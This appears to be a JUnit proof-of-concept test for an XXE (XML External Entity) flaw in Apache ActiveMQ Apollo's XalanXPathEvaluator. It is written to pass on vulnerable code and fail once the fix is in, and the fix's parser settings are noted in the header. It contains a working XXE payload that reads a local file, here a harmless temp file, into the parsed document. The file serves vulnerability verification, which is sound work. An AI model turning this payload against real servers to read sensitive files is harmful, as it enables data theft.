/**
 * Licensed to the Apache Software Foundation (ASF) under one or more
 * contributor license agreements.  See the NOTICE file distributed with
 * this work for additional information regarding copyright ownership.
 * The ASF licenses this file to You under the Apache License, Version 2.0
 * (the "License"); you may not use this file except in compliance with
 * the License.  You may obtain a copy of the License at
 *
 *      http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */
package org.apache.activemq.apollo.filter;

import junit.framework.TestCase;

import java.io.File;
import java.io.FileWriter;

/**
 * Demonstrates XXE (XML External Entity) vulnerability in XalanXPathEvaluator.
 *
 * GHSA-wmhw-hpwh-44pg: The DocumentBuilderFactory in evaluate(InputSource) is
 * created with no XXE protections (no disabling of external entities, no
 * disallow-doctype-decl). An attacker can send a crafted XML message body with
 * a DOCTYPE declaration referencing an external entity to read arbitrary files
 * from the server filesystem.
 *
 * The fix (APLO-366 / commit e5647554) adds:
 *   factory.setFeature("http://xml.org/sax/features/external-general-entities", false);
 *   factory.setFeature("http://xml.org/sax/features/external-parameter-entities", false);
 *   factory.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
 */
public class XalanXPathEvaluatorXXETest extends TestCase {

    private static final String SECRET_CONTENT = "LEAKED_SECRET_DATA_12345";
    private File secretFile;

    @Override
    protected void setUp() throws Exception {
        super.setUp();
        // Create a file simulating sensitive data on the server
        secretFile = File.createTempFile("xxe-secret-", ".txt");
        secretFile.deleteOnExit();
        FileWriter fw = new FileWriter(secretFile);
        fw.write(SECRET_CONTENT);
        fw.close();
    }

    @Override
    protected void tearDown() throws Exception {
        super.tearDown();
        if (secretFile != null && secretFile.exists()) {
            secretFile.delete();
        }
    }

    /**
     * Proves the XXE vulnerability: an attacker-controlled XML body with an
     * external entity reference causes the parser to read a local file.
     * The XPath expression then matches against the injected file content,
     * confirming that the entity was resolved.
     *
     * Expected behavior on VULNERABLE code: test PASSES (entity is resolved,
     * file content appears in parsed document, XPath matches).
     *
     * Expected behavior on FIXED code: test FAILS (entity resolution is blocked,
     * XPath cannot match the secret content).
     */
    public void testXXEFileDisclosure() throws Exception {
        String filePath = secretFile.getAbsolutePath();

        // Malicious XML payload: defines an external entity that reads a local file,
        // then includes it as the text content of the <data> element.
        String xxePayload =
            "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n" +
            "<!DOCTYPE foo [\n" +
            "  <!ENTITY xxe SYSTEM \"file://" + filePath + "\">\n" +
            "]>\n" +
            "<root><data>&xxe;</data></root>";

        // XPath that checks if the file content appears in the document.
        // If XXE is exploitable, <data> will contain the secret content.
        String xpath = "//root/data[text()='" + SECRET_CONTENT + "']";

        XalanXPathEvaluator evaluator = new XalanXPathEvaluator(xpath);

        // Create a mock filterable message with the XXE payload as body
        MockFilterable message = new MockFilterable(xxePayload);
        boolean result = evaluator.evaluate(message);

        // On vulnerable code, the entity is resolved and the XPath matches -> true
        assertTrue(
            "XXE vulnerability confirmed: external entity was resolved and file " +
            "content ('" + SECRET_CONTENT + "') was injected into the parsed XML. " +
            "The DocumentBuilderFactory allows external entities by default.",
            result
        );
    }

    /**
     * Additional test: demonstrates that even a simpler entity inclusion works,
     * showing the parser does not block DOCTYPE declarations at all.
     */
    public void testXXEWithInternalEntityStillParses() throws Exception {
        // An XML with an internal entity (no file read, but shows DOCTYPE is allowed)
        String xmlWithDoctype =
            "<?xml version=\"1.0\"?>\n" +
            "<!DOCTYPE foo [\n" +
            "  <!ENTITY greeting \"hello\">\n" +
            "]>\n" +
            "<root><msg>&greeting;</msg></root>";

        String xpath = "//root/msg[text()='hello']";
        XalanXPathEvaluator evaluator = new XalanXPathEvaluator(xpath);
        MockFilterable message = new MockFilterable(xmlWithDoctype);

        boolean result = evaluator.evaluate(message);
        assertTrue(
            "DOCTYPE declarations are allowed and entities are resolved. " +
            "This is a prerequisite for XXE attacks.",
            result
        );
    }

    /**
     * Minimal Filterable implementation for testing.
     */
    private static class MockFilterable implements Filterable {
        private final String body;

        MockFilterable(String body) {
            this.body = body;
        }

        @SuppressWarnings("unchecked")
        public <T> T getBodyAs(Class<T> type) throws FilterException {
            if (type == String.class) {
                return (T) body;
            }
            return null;
        }

        public Object getProperty(String name) {
            return null;
        }

        public Object getLocalConnectionId() {
            return null;
        }
    }
}
